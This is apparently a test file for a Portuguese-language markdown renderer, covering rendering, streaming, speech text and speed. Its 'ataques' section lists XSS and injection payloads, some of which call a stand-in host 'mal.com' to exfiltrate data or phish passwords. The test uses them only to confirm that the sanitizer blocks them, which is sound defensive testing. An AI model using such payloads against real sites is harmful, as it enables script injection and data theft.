import { abrir } from './ambiente.mjs'; import assert from 'assert';
const { CA, w, d, erros } = await abrir({ so: ['js/nucleo.js', 'js/icones.js', 'js/markdown.js'] }); const MD = CA.markdown;
const um = t => { const x = d.createElement('div'); MD.renderizar(t, x); return x; };
// quadros sob controle: cada passo desenha
let fila = []; w.requestAnimationFrame = f => { fila.push(f); return fila.length; }; w.cancelAnimationFrame = () => { fila = []; }; const quadro = () => { const f = fila; fila = []; const p = w.performance.now; quadro.n = (quadro.n || 0) + 1; w.performance.now = () => p.call(w.performance) + quadro.n * 1e6; f.forEach(x => x()); w.performance.now = p; };
let baixou = []; const desc = Object.getOwnPropertyDescriptor(w.HTMLImageElement.prototype, 'src'); Object.defineProperty(w.HTMLImageElement.prototype, 'src', { ...desc, set(v) { baixou.push(v); desc.set.call(this, v); } });

/* ---------- estrutura ---------- */
let x = um('# Oi\n\n| a | b |\n|:--|--:|\n| 1 | **2** |\n\n- [x] feito\n- [ ] falta\n\n[site](https://a.com/x) e https://b.com e a@b.com\n\nlinha 1\nlinha 2\n\nNota[^1] aqui.\n\n[^1]: Explica *isso*.');
assert(x.querySelector('.tabela-rolagem > table td[align=right] strong')); assert.equal(x.querySelectorAll('li.tarefa input[disabled]').length, 2); assert(x.querySelector('br')); assert.equal(x.querySelector('sup.nota').textContent, '1'); assert(x.querySelector('p.nota em'));
for (const a of x.querySelectorAll('a')) { assert.equal(a.target, '_blank'); assert(/noopener/.test(a.rel)); }
x = um('```js app.js\nconst a = "<b>";\n```'); let f = x.querySelector('figure.codigo'); assert.equal(f.querySelector('.codigo__lang').textContent, 'JavaScript'); assert.equal(f.dataset.arquivo, 'app.js'); assert(f.querySelector('.hljs-keyword')); assert.equal(f.querySelector('code').textContent, 'const a = "<b>";'); assert(f.querySelector('[aria-label="Copiar código"]'));
f = um('```\n' + 'l\n'.repeat(45) + '```').querySelector('figure'); assert(f.classList.contains('codigo--recolhido')); const b = f.querySelector('.codigo__mais'); assert.equal(b.textContent, 'Mostrar as 45 linhas'); b.click(); assert(!f.classList.contains('codigo--recolhido')); assert.equal(b.textContent, 'Recolher');
CA.blocosCodigo.registrar({ id: 'p', nome: 'Abrir prévia', icone: 'olho', quando: l => l === 'html', fazer: (c, l, ctx) => (globalThis.usou = [c, l, !!ctx.figura]) }); f = um('- item\n\n  ```html\n  <p>oi</p>\n  ```').querySelector('li figure'); f.querySelector('[aria-label="Abrir prévia"]').click(); assert.deepEqual(globalThis.usou, ['<p>oi</p>', 'html', true]); assert(!um('```js\n1\n```').querySelector('[aria-label="Abrir prévia"]'));
x = um('<details><summary>Ver</summary>\n\nTexto **forte**\n\n```js\n1\n```\n\n</details>\n\nfora'); assert(x.querySelector('details strong') && x.querySelector('details figure') && x.lastElementChild.textContent === 'fora');

/* ---------- fórmulas e preços ---------- */
const mat = t => um(t).querySelectorAll('.mat').length;
for (const t of ['$x^2$', 'a $a_1$ e $b_1$!', '\\(a*b\\)', '\\[\n\\frac{a}{b}\n\\]', '$$\nE=mc^2\n$$', 'texto\n$$x$$\nmais', '$2x + 1$', 'O valor $n$.', '- item $x$', '| a |\n|---|\n| $x$ |', '$x \\in R$.']) assert(mat(t) >= 1, t);
for (const t of ['R$ 10', 'custa R$10 ou R$20', '$5 e $10', 'de $10-$20', '$5 (ou R$ 25)', 'entre $5 e US$ 10', '$HOME/$USER', '`$x$`', 'custa $5', '```\n$x$\n```', 'preço $3 e taxa de R$ 4', '${a}-${b}', '$(x).y($z)']) assert.equal(mat(t), 0, t);
x = um('$$\\frac{1}{2}$$'); assert(x.querySelector('.mat--bloco math mfrac')); assert(!/annotation/i.test(x.innerHTML)); assert(um('$\\naoexiste{x}$').querySelector('code.mat-erro'));

/* ---------- ataques ---------- */
const ruins = [
  '<script>window.xss=1</script>', '<img src=x onerror="window.xss=1">', '<svg onload="window.xss=1"><script>window.xss=1</script></svg>', '[a](javascript:window.xss=1)', '[a](JaVaScRiPt&colon;window.xss=1)', '<a href="java&#10;script:window.xss=1">x</a>', '[a](data:text/html,<script>window.xss=1</script>)', '[a](vbscript:x)', '![a](javascript:window.xss=1)',
  '<iframe src="https://mal.com"></iframe>', '<form action="https://mal.com"><input name=senha type=password><button>ok</button></form>', '<style>*{display:none}</style>', '<p style="position:fixed;inset:0" class="btn btn--principal" id="app" name="CA">x</p>', '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.xss=1&gt;">', '<math><mi xlink:href="javascript:window.xss=1">x</mi></math>', '$\\href{javascript:window.xss=1}{x}$', '$\\htmlData{x=y}{a}$ $\\includegraphics{https://mal.com/x.png}$', '$<img src=x onerror=window.xss=1>$', '$$\\text{<script>window.xss=1</script>}$$',
  '```mermaid\ngraph TD; A["<img src=x onerror=window.xss=1>"]-->B\n```', '```html"><img src=x onerror=window.xss=1>\n<script>window.xss=1</script>\n```', '`<img src=x onerror=window.xss=1>`', '<span data-mat="i"><img src=x onerror=window.xss=1></span>', '<pre data-aberto=1><code data-info="js"><script>window.xss=1</script></code></pre>', '<details open ontoggle="window.xss=1"><summary>a</summary></details>',
  '<noscript><p title="</noscript><img src=x onerror=window.xss=1>">', '<object data="x"></object><embed src=x><base href="https://mal.com/"><link rel=stylesheet href="https://mal.com/a.css"><meta http-equiv=refresh content="0;url=https://mal.com">', '<video src=x onerror=window.xss=1 poster="https://mal.com/x.png">', '<table background="https://mal.com/x.png"><tr><td>a</td></tr></table>', '![x](https://mal.com/roubo?d=segredo)', '<img srcset="https://mal.com/a.png 1x">', '<img src="//mal.com/a.png">', '[x]: javascript:window.xss=1\n\n[x]', '[^1]: <img src=x onerror=window.xss=1>\n\na[^1]', '<input type=image src="https://mal.com/x" formaction="javascript:window.xss=1">', '<a href="https://ok.com" onclick="window.xss=1" ping="https://mal.com">x</a>', '<template><img src=x onerror=window.xss=1></template>', '<select><option><img src=x onerror=window.xss=1></select>', '<!--><img src=x onerror=window.xss=1>-->', '| a |\n|---|\n| <img src=x onerror=window.xss=1> |', '![" onerror="window.xss=1](data:image/png;base64,AAAA)', '![x](data:text/html;base64,AAAA)'
];
const OKTAG = new Set('A B STRONG I EM U S DEL INS MARK SMALL SUB SUP KBD SAMP VAR ABBR Q CITE CODE BR IMG P DIV SPAN CENTER H1 H2 H3 H4 H5 H6 HR BLOCKQUOTE UL OL LI DL DT DD TABLE CAPTION THEAD TBODY TFOOT TR TH TD DETAILS SUMMARY PRE INPUT FIGURE FIGCAPTION BUTTON svg path rect circle'.split(' '));
const MATEMATICA = 'http://www.w3.org/1998/Math/MathML';
function vigiar(raiz, de) {
  for (const n of raiz.querySelectorAll('*')) {
    assert(n.namespaceURI === MATEMATICA || OKTAG.has(n.nodeName), `${n.nodeName} em ${de}`);
    if (n.closest('button')) continue;
    for (const a of n.attributes) {
      assert(!/^on/i.test(a.name), a.name + ' em ' + de); assert(!['style', 'id', 'name', 'srcset', 'poster', 'background', 'action', 'formaction', 'ping', 'xlink:href'].includes(a.name.toLowerCase()), a.name + ' em ' + de);
      if (a.name === 'href') assert(/^(https?:|mailto:|tel:)/i.test(a.value), a.value); if (a.name === 'src') assert(/^data:image\//.test(a.value), a.value);
    }
    if (n.nodeName === 'P') assert(!n.classList.contains('btn'));
  }
}
baixou = [];
for (const r of ruins) for (const t of [r, 'antes ' + r, '- ' + r, '> ' + r + '\n\ndepois']) {
  vigiar(um(t), t); d.body.append(um(t));
  const alvo = d.createElement('div'); d.body.append(alvo); const fl = MD.fluxo(alvo); for (let i = 1; i <= t.length; i++) { fl.atualizar(t.slice(0, i)); quadro(); vigiar(alvo, t.slice(0, i)); } fl.terminar(); vigiar(alvo, t); assert.equal(alvo.innerHTML, um(t).innerHTML, t);
}
await new Promise(r => setTimeout(r, 50)); assert.equal(w.xss, undefined); assert(baixou.every(u => /^data:image\//.test(u)), 'nenhuma imagem remota baixada'); d.body.replaceChildren();
assert(/<script>/.test(um('use a tag <script> aqui').textContent)); assert.equal(um('<section>oi</section>').querySelector('section'), null);
// imagem remota só com clique; depois do clique não pergunta de novo
x = um('![gráfico](https://ex.com/a.png)'); const br = x.querySelector('button.img-remota'); assert(/ex\.com/.test(br.textContent)); br.click(); const im = x.querySelector('img'); assert.equal(im.src, 'https://ex.com/a.png'); assert.equal(im.getAttribute('referrerpolicy'), 'no-referrer'); assert(um('![gráfico](https://ex.com/a.png)').querySelector('img')); assert(um('![x](data:image/png;base64,AAAA)').querySelector('img.img-resposta')); assert(!um('![x](http://ex.com/b.png)').querySelector('button'));

/* ---------- chegando em pedaços ---------- */
const DOC = `# Guia de *teste*

Texto com **negrito**, *itálico*, \`código\`, ~~riscado~~ e [um link](https://exemplo.com/a_(b)?c=1 "título").
Segunda linha com **negrito e \`código dentro\` junto**.

1. Primeiro
2. Segundo com $a_1 + b_1$

   continua o item

   \`\`\`js
   const x = \`a\${1}\`; // **nada**
   \`\`\`
3. Terceiro
   - filho *um*
   - filho __dois__

- [ ] fazer
- [x] feito

2026 foi um ano. Itens:
- a
- b

* * *

| Nome | Preço | Nota |
|:-----|:-----:|-----:|
| Ana | R$ 10,50 | **9** |
| Bia \\| Cia | $5 | \`a|b\` |

> Citação com **força**
> e outra linha
>
> - lista dentro

\`\`\`html index.html
<!DOCTYPE html>
<script>alert("oi")</script>
${'<p class="a">linha</p>\n'.repeat(40)}
\`\`\`

Conta: \\(x*y\\) e bloco

\\[
\\int_0^1 x^2\\,dx = \\frac{1}{3}
\\]

$$
\\begin{pmatrix}a&b\\\\c&d\\end{pmatrix}
$$

<details>
<summary>Mais</summary>

Dentro **do** detalhe.

</details>

Referência [aqui][ref] e nota[^n1]. Sub-título
---

    código indentado
    segunda

~~~python
def f(a, b):
    return a*b  # \`\`\`
~~~

Uma tag <section> solta, 5 * 3 * 2 e a_b_c, 1 < 2 > 0. ![foto](https://ex.org/f.png)

1. a

2. b

texto final com emoji 👩‍👩‍👧 e fim.

[ref]: https://ref.com/x "Ref"
[^n1]: A nota com [link](https://nota.com).
`;
const alvoIgual = (doc, cortes, nome) => {
  const alvo = d.createElement('div'); d.body.append(alvo); const fl = MD.fluxo(alvo); for (const c of cortes) { fl.atualizar(doc.slice(0, c)); quadro(); } fl.terminar(doc);
  const a = alvo.innerHTML, b = um(doc).innerHTML; if (a !== b) { let i = 0; while (a[i] === b[i]) i++; assert.fail(`${nome}\nfluxo: ${a.slice(Math.max(0, i - 80), i + 120)}\núnico: ${b.slice(Math.max(0, i - 80), i + 120)}`); } alvo.remove();
};
let sem = 7; const alea = () => (sem = (sem * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
alvoIgual(DOC, Array.from({ length: DOC.length }, (_, i) => i + 1), 'letra por letra'); alvoIgual(DOC.replace(/\n/g, '\r\n'), Array.from({ length: DOC.length }, (_, i) => i + 1), 'CRLF');
for (let k = 0; k < 60; k++) { const c = []; let p = 0; while (p < DOC.length) c.push(p += 1 + (alea() * [3, 12, 60, 400][k % 4] | 0)); alvoIgual(DOC, c, 'corte ' + k); }
// ordens aleatórias de blocos, para achar vizinhanças ruins
const PED = DOC.split(/\n\n(?=\S)/); for (let k = 0; k < 120; k++) { const doc = Array.from({ length: 7 }, () => PED[alea() * PED.length | 0]).join(alea() < .3 ? '\n' : '\n\n'); const c = []; let p = 0; while (p < doc.length) c.push(p += 1 + (alea() * 25 | 0)); alvoIgual(doc, c, 'mistura ' + k + '\n' + doc); }
// nada pisca no meio: marcas abertas nunca aparecem cruas
{
  const alvo = d.createElement('div'), fl = MD.fluxo(alvo), t = 'Isto é **muito importante** e `código` e [um link](https://a.com/bem/longo) no *fim*.\n\n- **a**: b\n- c\n\n| x | y |\n|---|---|\n| 1 | 2 |\n\n```js\nlet a\n```\nfim';
  for (let i = 1; i <= t.length; i++) { fl.atualizar(t.slice(0, i)); quadro(); const v = [...alvo.querySelectorAll('p,li,td,th')].map(n => n.textContent).join('\n'); assert(!/[*`|]|\]\(|https/.test(v), JSON.stringify([t.slice(0, i).slice(-20), v.slice(-60)])); assert(!alvo.querySelector('h1,h2')); }
  fl.terminar();
}
// nós que já fecharam continuam os mesmos, inclusive o bloco de código em andamento
{
  const alvo = d.createElement('div'); d.body.append(alvo); const fl = MD.fluxo(alvo), ev = []; const off = CA.bus.on('codigo:fechou', e => ev.push(e));
  fl.atualizar('Um\n\nDois **x'); quadro(); const p1 = alvo.children[0], p2 = alvo.children[1], st = p2.querySelector('strong'); fl.atualizar('Um\n\nDois **xis** e\n\n```js\nlet a = 1\n'); quadro(); assert(alvo.children[0] === p1 && alvo.children[1] === p2 && p2.querySelector('strong') === st); const fig = alvo.querySelector('figure'); assert(fig.classList.contains('codigo--abrindo') && !fig.querySelector('.hljs-keyword') && !fig.querySelector('button'));
  fl.atualizar('Um\n\nDois **xis** e\n\n```js\nlet a = 1\n' + 'b()\n'.repeat(50)); quadro(); assert(fig.classList.contains('codigo--recolhido')); fig.querySelector('.codigo__mais').click(); fl.atualizar('Um\n\nDois **xis** e\n\n```js\nlet a = 1\n' + 'b()\n'.repeat(50) + '```\n\nfim'); quadro(); assert(alvo.querySelector('figure') === fig && fig.querySelector('.hljs-keyword') && !fig.classList.contains('codigo--recolhido'), 'aberto pela pessoa continua aberto'); assert.equal(ev.length, 1); assert.equal(ev[0].lang, 'js');
  fl.atualizar('Recomeçou'); quadro(); assert.equal(alvo.textContent, 'Recomeçou'); fl.terminar(); fl.atualizar('depois'); quadro(); assert.equal(alvo.textContent, 'Recomeçou'); off(); alvo.remove();
}

/* ---------- texto para voz e cópia ---------- */
const V = t => MD.paraTexto(t), casos = [
  ['## Título\n\nOi, **você**.', 'Título.\nOi, você.'], ['Custa R$ 1.234,50 ou US$ 5', 'Custa 1234 reais e 50 centavos ou 5 dólares.'], ['R$ 1,00 e R$ 0,05', '1 real e 5 centavos.'], ['R$ 2,5 milhões', '2,5 milhões de reais.'], ['São 25% de 1.500.000', 'São 25 por cento de 1500000.'], ['Dia 01/05/2026 às 14:30', 'Dia primeiro de maio de 2026 às 14 e 30.'], ['Veja [o guia](https://a.com/b)', 'Veja o guia.'], ['Veja https://www.site.com.br/x?y=1 já', 'Veja link de site.com.br já.'], ['A → B', 'A, B.'], ['Pi é 3.14', 'Pi é 3,14.'], ['Use `npm i` 🚀 agora', 'Use npm i agora.'], ['20°C e 80 km/h', '20 graus Celsius e 80 quilômetros por hora.'], ['$x^2 + 1 = \\frac{a}{b}$', 'x ao quadrado mais 1 igual a a sobre b.'], ['antes\n\n```js\nx\n```\n\ndepois', 'antes.\ndepois.'], ['1. um\n2. dois', '1: um.\n2: dois.'], ['5 < 6 & x >= 2', '5 menor que 6 e x maior ou igual a 2.'], ['versão 2.0.1 do GPT-4.1', 'versão 2.0.1 do GPT-4.1.'], ['10–20 pessoas', '10 a 20 pessoas.'], ['<script>x</script> oi', 'script>x/script> oi.']
];
for (const [a, b] of casos.slice(0, -1)) assert.equal(V(a), b, a);
assert.equal(V('| N | P |\n|--|--|\n| Ana | R$ 10 |'), 'N: Ana, P: 10 reais.'); assert(/^Tabela na tela com 2 colunas, a, b, e 6 linhas\.$/.test(V('| a | b |\n|--|--|\n' + '| 1 | 2 |\n'.repeat(6))));
assert.equal(MD.paraTexto('# T\n\n**a** [b](https://c.com)\n\n```js\nx=1\n```\n\n- [x] ok', { modo: 'copia' }), 'T\n\na b (https://c.com)\n\nx=1\n\n- [x] ok');

/* ---------- velocidade: 100 KB ---------- */
let G = ''; while (G.length < 100000) G += DOC.replace(/\[ref\]:.*\n/, '').replace('n1', 'n' + G.length) + '\n\n';
let t0 = performance.now(); um(G); const unico = performance.now() - t0; const alvo = d.createElement('div'); d.body.append(alvo); const fl = MD.fluxo(alvo); let pior = 0, soma = 0, q = 0;
for (let i = 200; i < G.length; i += 200) { fl.atualizar(G.slice(0, i)); t0 = performance.now(); quadro(); const g = performance.now() - t0; pior = Math.max(pior, g); soma += g; q++; } fl.terminar(G);
let C1 = '```js\n' + 'const abc = funcao(1, "dois");\n'.repeat(3300); const a2 = d.createElement('div'); d.body.append(a2); const f2 = MD.fluxo(a2); t0 = performance.now(); let q2 = 0; for (let i = 100; i < C1.length; i += 500) { f2.atualizar(C1.slice(0, i)); quadro(); q2++; } const cod = (performance.now() - t0) / q2; f2.terminar(C1 + '```');
let P1 = 'palavra **forte** e `cod` '.repeat(800); const f3 = MD.fluxo(d.createElement('div')); t0 = performance.now(); let q3 = 0; for (let i = 100; i < P1.length; i += 200) { f3.atualizar(P1.slice(0, i)); quadro(); q3++; } f3.terminar();
console.log(`100 KB em jsdom: de uma vez ${unico | 0} ms; em ${q} quadros, média ${(soma / q).toFixed(1)} ms, pior ${pior | 0} ms; código de 100 KB, ${cod.toFixed(2)} ms por quadro; parágrafo de 20 KB, ${((performance.now() - t0) / q3).toFixed(1)} ms por quadro`);
assert(soma / q < 40 && cod < 8);
t0 = performance.now(); for (const m of ['$'.repeat(20000), '\\('.repeat(8000), '['.repeat(8000), '*a'.repeat(8000), '`'.repeat(9999) + 'a', '<'.repeat(20000), '$a'.repeat(8000), '> '.repeat(300) + 'a', '| a '.repeat(3000) + '\n']) { const t1 = performance.now(); um(m); const f = MD.fluxo(d.createElement('div')); f.atualizar(m); quadro(); f.terminar(); const g = performance.now() - t1; if (g > 400) console.log('lento', JSON.stringify(m.slice(0, 6)), g | 0); }
assert.deepEqual(erros, []); console.log('markdown ok'); process.exit(0);
